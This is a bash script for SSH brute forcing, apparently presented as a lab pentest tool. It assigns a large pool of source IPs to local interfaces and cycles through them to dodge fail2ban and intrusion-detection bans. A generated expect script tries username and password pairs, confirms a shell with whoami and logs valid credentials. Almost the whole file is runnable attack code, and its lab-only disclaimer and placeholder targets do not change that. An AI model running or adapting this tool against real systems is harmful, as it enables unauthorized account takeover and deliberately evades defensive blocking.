#!/bin/bash

# ============================================================================
# SSH Brute Force Tool - Smart IP Cycling + Fail2Ban/NIDS Evasion Simulation
# ============================================================================
# LAB USE ONLY. For use exclusively against systems you own or are
# explicitly authorised to test (e.g. isolated pentest lab environments,
# CTF ranges). Do not point this at any system without written authorisation.
#
# All usernames/passwords below are generic placeholders for demonstration.
# ============================================================================

TARGET="192.168.100.50"   # Example lab target — replace with your own
TARGET_PORT="22"
SUCCESS_FILE="successful_logins.txt"
LOG_FILE="ssh_attempts.log"

# Color codes
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

# Placeholder users — replace with your own lab target's account list
declare -a USERS=("alice" "bob" "carol" "dave" "eve" "frank" "grace" "heidi" "ivan" "judy" "mallory")

# MASSIVE IP POOL - Multiple subnets and ranges
declare -a SOURCE_IPS=(
    # 192.168.100.x range (70+ IPs)
    "192.168.100.10" "192.168.100.21" "192.168.100.22" "192.168.100.23" "192.168.100.24" "192.168.100.25"
    "192.168.100.26" "192.168.100.27" "192.168.100.28" "192.168.100.29" "192.168.100.30" "192.168.100.31"
    "192.168.100.32" "192.168.100.33" "192.168.100.34" "192.168.100.35" "192.168.100.36" "192.168.100.37"
    "192.168.100.38" "192.168.100.39" "192.168.100.40" "192.168.100.41" "192.168.100.42" "192.168.100.43"
    "192.168.100.44" "192.168.100.45" "192.168.100.46" "192.168.100.47" "192.168.100.48" "192.168.100.49"
    "192.168.100.51" "192.168.100.52" "192.168.100.53" "192.168.100.54" "192.168.100.55" "192.168.100.56"
    "192.168.100.57" "192.168.100.58" "192.168.100.59" "192.168.100.60" "192.168.100.61" "192.168.100.62"
    "192.168.100.63" "192.168.100.64" "192.168.100.65" "192.168.100.66" "192.168.100.67" "192.168.100.68"
    "192.168.100.69" "192.168.100.70" "192.168.100.71" "192.168.100.72" "192.168.100.73" "192.168.100.74"
    "192.168.100.75" "192.168.100.76" "192.168.100.77" "192.168.100.78" "192.168.100.79" "192.168.100.80"
    "192.168.100.81" "192.168.100.82" "192.168.100.83" "192.168.100.84" "192.168.100.85" "192.168.100.86"
    "192.168.100.87" "192.168.100.88" "192.168.100.89" "192.168.100.90" "192.168.100.91" "192.168.100.92"
    "192.168.100.93" "192.168.100.94" "192.168.100.95" "192.168.100.96" "192.168.100.97" "192.168.100.98"
    "192.168.100.99" "192.168.100.101" "192.168.100.102" "192.168.100.103" "192.168.100.104" "192.168.100.105"

    # 10.0.0.x range (40+ IPs)
    "10.0.0.10" "10.0.0.11" "10.0.0.12" "10.0.0.13" "10.0.0.14" "10.0.0.15" "10.0.0.16" "10.0.0.17"
    "10.0.0.18" "10.0.0.19" "10.0.0.20" "10.0.0.21" "10.0.0.22" "10.0.0.23" "10.0.0.24" "10.0.0.25"
    "10.0.0.26" "10.0.0.27" "10.0.0.28" "10.0.0.29" "10.0.0.30" "10.0.0.31" "10.0.0.32" "10.0.0.33"
    "10.0.0.34" "10.0.0.35" "10.0.0.36" "10.0.0.37" "10.0.0.38" "10.0.0.39" "10.0.0.40" "10.0.0.41"
    "10.0.0.42" "10.0.0.43" "10.0.0.44" "10.0.0.45" "10.0.0.46" "10.0.0.47" "10.0.0.48" "10.0.0.49"

    # 172.16.0.x range (30+ IPs)
    "172.16.0.10" "172.16.0.11" "172.16.0.12" "172.16.0.13" "172.16.0.14" "172.16.0.15" "172.16.0.16"
    "172.16.0.17" "172.16.0.18" "172.16.0.19" "172.16.0.20" "172.16.0.21" "172.16.0.22" "172.16.0.23"
    "172.16.0.24" "172.16.0.25" "172.16.0.26" "172.16.0.27" "172.16.0.28" "172.16.0.29" "172.16.0.30"
    "172.16.0.31" "172.16.0.32" "172.16.0.33" "172.16.0.34" "172.16.0.35" "172.16.0.36" "172.16.0.37"
    "172.16.0.38" "172.16.0.39" "172.16.0.40"

    # 192.168.1.x range (alternative)
    "192.168.1.10" "192.168.1.11" "192.168.1.12" "192.168.1.13" "192.168.1.14" "192.168.1.15"
    "192.168.1.16" "192.168.1.17" "192.168.1.18" "192.168.1.19" "192.168.1.20" "192.168.1.21"
)

# Placeholder wordlist — replace with your own authorised assessment wordlist
declare -a TIER1_PASSWORDS=(
    "Password1" "password" "123456" "qwerty123" "letmein" "welcome1"
    "Password123!" "changeme" "admin@123" "P@ssw0rd" "admin123" "test1234"
)

# IP status tracking
declare -A IP_STATUS
declare -g current_ip_index=0

# SMART IP SELECTION - Skip banned IPs immediately
get_next_fresh_ip() {
    local max_attempts=3  # Try 3 times to find fresh IP
    local attempts=0

    while [ $attempts -lt $max_attempts ]; do
        # Cycle through all available IPs
        for ((i=0; i<${#SOURCE_IPS[@]}; i++)); do
            local test_index=$(( (current_ip_index + i) % ${#SOURCE_IPS[@]} ))
            local ip="${SOURCE_IPS[$test_index]}"

            # Skip if IP is banned or has errors
            if [[ "${IP_STATUS[$ip]}" != "banned" && "${IP_STATUS[$ip]}" != "error" ]]; then
                current_ip_index=$((test_index + 1))
                echo "$ip"
                return 0
            fi
        done

        ((attempts++))
        echo "Cycle $attempts: All IPs used, resetting non-banned ones..." >&2

        # Reset non-banned IPs for another round
        for ip in "${SOURCE_IPS[@]}"; do
            if [[ "${IP_STATUS[$ip]}" != "banned" ]]; then
                IP_STATUS["$ip"]=""
            fi
        done
    done

    # If still no fresh IP, return first available
    echo "${SOURCE_IPS[0]}"
    return 1
}

# Massive IP setup
setup_massive_ip_pool() {
    echo -e "${YELLOW}Setting up MASSIVE IP pool across multiple subnets...${NC}"
    local ip_count=0

    # Setup 192.168.100.x range
    for ((i=21; i<=105; i++)); do
        if [ "$i" -ne 50 ] && [ "$i" -ne 100 ]; then  # Skip target and broadcast
            local ip="192.168.100.$i"
            if sudo ip addr add "$ip/24" dev eth0 2>/dev/null; then
                ((ip_count++))
            fi
        fi
    done

    # Try to setup 10.0.0.x range (on eth1 or create virtual interface)
    for ((i=10; i<=49; i++)); do
        local ip="10.0.0.$i"
        # Try on existing interfaces first
        if sudo ip addr add "$ip/24" dev eth1 2>/dev/null || sudo ip addr add "$ip/24" dev eth0 2>/dev/null; then
            ((ip_count++))
        fi
    done

    # Setup 172.16.0.x range
    for ((i=10; i<=40; i++)); do
        local ip="172.16.0.$i"
        if sudo ip addr add "$ip/24" dev eth1 2>/dev/null || sudo ip addr add "$ip/24" dev eth0 2>/dev/null; then
            ((ip_count++))
        fi
    done

    # Try 192.168.1.x range
    for ((i=10; i<=21; i++)); do
        local ip="192.168.1.$i"
        if sudo ip addr add "$ip/24" dev eth1 2>/dev/null; then
            ((ip_count++))
        fi
    done

    echo "✅ Successfully configured: $ip_count additional IPs"
    echo "📊 Total IP pool size: ${#SOURCE_IPS[@]} addresses"

    # Show breakdown
    local banned_count=0
    local fresh_count=0
    for ip in "${SOURCE_IPS[@]}"; do
        if [[ "${IP_STATUS[$ip]}" == "banned" ]]; then
            ((banned_count++))
        else
            ((fresh_count++))
        fi
    done

    echo "🟢 Fresh IPs: $fresh_count | 🔴 Banned IPs: $banned_count"
    sleep 2
}

# IMPROVED SSH attempt with immediate IP cycling on bans
attempt_ssh_with_smart_cycling() {
    local user="$1"
    local password="$2"
    local attempt_num="$3"
    local tier="$4"

    local source_ip=$(get_next_fresh_ip)

    echo -e "${BLUE}[Attempt $attempt_num - $tier]${NC} ${YELLOW}$user:$password${NC} from ${BLUE}$source_ip${NC}"

    # Enhanced expect script with better error handling
    cat > /tmp/ssh_attempt.exp << 'EOF'
#!/usr/bin/expect -f
set timeout 12
set user [lindex $argv 0]
set password [lindex $argv 1]
set target [lindex $argv 2]
set source_ip [lindex $argv 3]

spawn ssh -o ConnectTimeout=8 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -b $source_ip $user@$target

expect {
    "password:" {
        send "$password\r"
        expect {
            -re "\\\$.*" {
                send "whoami\r"
                expect -re "\\\$.*"
                send "exit\r"
                exit 0
            }
            -re "#.*" {
                send "whoami\r"
                expect -re "#.*"
                send "exit\r"
                exit 0
            }
            "Permission denied" { exit 1 }
            "Access denied" { exit 1 }
            "Login incorrect" { exit 1 }
            "Connection closed" { exit 2 }
            "Connection reset" { exit 2 }
            timeout { exit 3 }
        }
    }
    "Connection refused" { exit 2 }
    "No route to host" { exit 2 }
    "Connection closed" { exit 2 }
    "Connection reset" { exit 2 }
    "Network is unreachable" { exit 2 }
    timeout { exit 3 }
    eof { exit 2 }
}
EOF

    chmod +x /tmp/ssh_attempt.exp
    /tmp/ssh_attempt.exp "$user" "$password" "$TARGET" "$source_ip" 2>/dev/null
    local result=$?
    rm -f /tmp/ssh_attempt.exp

    case $result in
        0)
            echo -e "${GREEN}✅ REAL SUCCESS!${NC} Shell access: ${YELLOW}$user:$password${NC}"
            echo "[$tier] $user:$password (from $source_ip)" >> "$SUCCESS_FILE"
            IP_STATUS["$source_ip"]="success"
            return 0
            ;;
        1)
            echo -e "${RED}❌ AUTH FAILED${NC} - Wrong password"
            IP_STATUS["$source_ip"]="used"
            return 1
            ;;
        2)
            echo -e "${RED}🚫 CONNECTION BANNED${NC} - IP $source_ip blocked, will skip"
            IP_STATUS["$source_ip"]="banned"
            return 2
            ;;
        3)
            echo -e "${YELLOW}⏱️ TIMEOUT${NC} - Network timeout"
            IP_STATUS["$source_ip"]="timeout"
            return 3
            ;;
        *)
            echo -e "${RED}❓ UNKNOWN ERROR${NC} - Result: $result"
            return 4
            ;;
    esac
}

# Main execution with improved flow
main() {
    echo -e "${GREEN}=== ADVANCED SSH BRUTE FORCE - Smart IP Cycling ===${NC}"
    echo "🎯 Target: $TARGET:$TARGET_PORT"
    echo "🧠 Strategy: Immediately cycle IPs on connection issues"
    echo "📈 Massive IP pool across multiple subnets"
    echo ""

    setup_massive_ip_pool

    if ! command -v expect &> /dev/null; then
        echo -e "${RED}Error: expect not found${NC}"
        exit 1
    fi

    local attempt_count=0
    local success_count=0
    local banned_count=0

    echo -e "${GREEN}=== STARTING SMART ATTACK ===${NC}"

    # Process each user with smart IP cycling
    for user in "${USERS[@]}"; do
        echo -e "\n${YELLOW}--- Testing user: $user ---${NC}"

        for password in "${TIER1_PASSWORDS[@]}"; do
            ((attempt_count++))

            # Get status update
            local fresh_ips=0
            for ip in "${SOURCE_IPS[@]}"; do
                if [[ "${IP_STATUS[$ip]}" != "banned" ]]; then
                    ((fresh_ips++))
                fi
            done

            if [ $fresh_ips -lt 5 ]; then
                echo -e "${YELLOW}⚠️  Warning: Only $fresh_ips fresh IPs remaining${NC}"
            fi

            attempt_ssh_with_smart_cycling "$user" "$password" "$attempt_count" "TIER1"
            local result=$?

            if [ $result -eq 0 ]; then
                ((success_count++))
                echo -e "${GREEN}🎉 SUCCESS! Found valid login!${NC}\n"
            elif [ $result -eq 2 ]; then
                ((banned_count++))
                echo -e "${BLUE}🔄 Auto-cycling to fresh IP for next attempt${NC}"
            fi

            # Brief pause between attempts
            sleep 1
        done

        echo -e "${BLUE}--- Completed $user (${#TIER1_PASSWORDS[@]} passwords tested) ---${NC}"
    done

    # Final comprehensive results
    echo -e "\n${GREEN}=== FINAL COMPREHENSIVE RESULTS ===${NC}"
    echo "📊 Total attempts: $attempt_count"
    echo "✅ Real successful logins: $success_count"
    echo "🚫 IPs banned during attack: $banned_count"

    # Show IP status breakdown
    local total_banned=0
    for ip in "${SOURCE_IPS[@]}"; do
        if [[ "${IP_STATUS[$ip]}" == "banned" ]]; then
            ((total_banned++))
        fi
    done
    echo "📈 Total IPs banned: $total_banned/${#SOURCE_IPS[@]}"

    if [ -f "$SUCCESS_FILE" ] && [ -s "$SUCCESS_FILE" ]; then
        echo -e "\n${GREEN}🎉 VERIFIED SUCCESSFUL CREDENTIALS:${NC}"
        cat "$SUCCESS_FILE"
    else
        echo -e "\n${YELLOW}No successful logins found${NC}"
        echo "This suggests strong fail2ban protection or incorrect password guesses"
    fi
}

main "$@"